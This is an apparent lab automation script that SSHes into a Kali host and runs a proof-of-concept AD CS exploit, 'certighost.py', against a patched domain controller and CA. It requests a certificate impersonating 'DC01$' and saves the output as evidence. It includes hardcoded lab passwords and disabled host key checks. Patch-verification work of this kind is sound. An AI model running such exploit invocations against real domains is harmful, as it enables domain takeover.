#!/usr/bin/env bash
# cleanup2-step4b-certighost.sh - run the Certighost PoC against patched-latest.
# Assumes DC01, CA01 and Kali are running at the branch.
set -uo pipefail
cd "$(dirname "$0")"
source ./00-lab-vars.sh
LOG=/tmp/adcs-lab/cleanup2-certighost.log
EVID=/opt/adcs-lab/evidence/02-config/2C/patched-latest
mkdir -p "$EVID"
: > "$LOG"
log() { printf '[%s] %s\n' "$(date '+%H:%M:%S')" "$*" | tee -a "$LOG"; }
ASKPASS=/tmp/adcs-lab/askpass.sh
printf '#!/bin/sh\necho kali\n' > "$ASKPASS"; chmod +x "$ASKPASS"
kali() { SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=20 kali@10.0.1.154 "export PATH=\$HOME/.local/bin:\$PATH; unset KRB5CCNAME; $1" 2>/dev/null; }

log "preflight on Kali"
kali "ls -d /home/labuser/poc-cve-2026-54121 /home/labuser/ghost-venv 2>&1; /home/labuser/ghost-venv/bin/python -c 'import impacket; print(impacket.__file__)' 2>&1; sudo -n true 2>&1; echo SUDO_RC=\$?"
log "run PoC as root (timeout 600s)"
kali "cd /home/labuser/poc-cve-2026-54121 && timeout 600 sudo /home/labuser/ghost-venv/bin/python certighost.py -d lab.local -u alice -p 'P@ssw0rd-alice' --dc-ip 10.0.0.10 --ca-ip 10.0.0.11 --ca LAB-CA01-CA --listener 10.0.0.50 --target-san 'DC01\$' > /tmp/certighost-latest.txt 2>&1; echo RC=\$? >> /tmp/certighost-latest.txt; tail -40 /tmp/certighost-latest.txt"
kali "cat /tmp/certighost-latest.txt" > "$EVID/certighost-latest.txt" 2>/dev/null
log "captured $(wc -l < "$EVID/certighost-latest.txt") lines"
log DONE
